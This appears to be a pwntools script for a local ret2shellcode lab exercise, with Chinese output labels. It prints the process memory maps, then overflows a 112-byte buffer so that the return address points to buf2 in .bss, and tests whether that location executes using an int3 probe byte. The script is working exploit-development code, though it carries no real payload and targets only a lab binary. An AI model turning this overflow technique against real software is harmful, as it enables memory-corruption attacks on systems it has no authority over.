#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

from pwn import ELF, context, p32, process

context(arch="i386", os="linux", log_level="error")

BIN = "/root/lab2/targets/ex2a/ret2shellcode"
elf = ELF(BIN, checksec=False)
buf2 = elf.symbols["buf2"]
PAD = 112

print(f"[*] buf2 = {buf2:#x}")

p = process(BIN)
pid = p.pid
p.recvuntil(b"!!!\n")
print(f"\n[证据1] pid={pid} 的相关映射：")
with open(f"/proc/{pid}/maps") as fh:
    for line in fh:
        low = line.split()[0]
        try:
            start = int(low.split("-")[0], 16)
        except ValueError:
            continue
        if 0x08048000 <= start < 0x08050000 or "[stack]" in line:
            print("   " + line.rstrip())
p.close()


def probe(target: int, code: bytes, tag: str) -> int | None:
    q = process(BIN)
    q.recvuntil(b"!!!\n")
    q.sendline(code.ljust(PAD, b"A") + p32(target))
    q.sendline(b"exit")
    try:
        q.recvall(timeout=2)
    except Exception:
        pass
    rc = q.poll()
    q.close()
    print(f"   {tag:<28} target={target:#x} 退出状态={rc}")
    return rc


print("\n[证据2] int3 探针")
probe(buf2, b"\xcc", "buf2(.bss) + int3")
